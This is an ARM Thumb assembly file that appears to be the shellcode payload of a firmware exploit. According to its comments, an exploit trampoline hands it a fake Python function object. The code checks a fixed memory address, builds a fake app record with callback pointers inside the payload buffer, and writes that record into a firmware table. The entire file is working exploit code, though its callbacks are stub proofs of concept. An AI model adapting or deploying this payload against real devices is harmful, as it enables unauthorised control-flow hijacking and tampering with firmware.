.syntax unified
.thumb
.section .text
.global evo_entry
.type evo_entry, %function
.thumb_func
evo_entry:
    /* The exploit trampoline passes its fake function object as r0. */
    ldr     r3, =0x200a75d8
    ldr     r1, =0x00647e6c
    ldr     r2, [r3]
    cmp     r2, r1
    bne     mismatch
    ldr     r1, [r0, #12]   /* payload bytearray object */
    ldr     r1, [r1, #12]   /* payload items pointer = this code's base */
    add.w   r2, r1, #0x80  /* writable app record inside payload bytearray */
    movs    r0, #0xb6
    str     r0, [r2]
    ldr     r0, =0x005bc1fe /* firmware's Python name */
    str     r0, [r2, #4]
    add.w   r0, r1, #0x60
    adds    r0, #1
    str     r0, [r2, #8]
    add.w   r0, r1, #0x64
    adds    r0, #1
    str     r0, [r2, #12]
    add.w   r0, r1, #0x68
    adds    r0, #1
    str     r0, [r2, #16]
    str     r2, [r3]
    movs    r0, #85       /* Python integer 42 */
    bx      lr
mismatch:
    movs    r0, #1        /* Python integer 0 */
    bx      lr

.org 0x60
callback_init:
    movs    r0, #91
    bx      lr
.org 0x64
callback_second:
    movs    r0, #92
    bx      lr
.org 0x68
callback_third:
    movs    r0, #93
    bx      lr

.org 0x80
record:
    .space 20
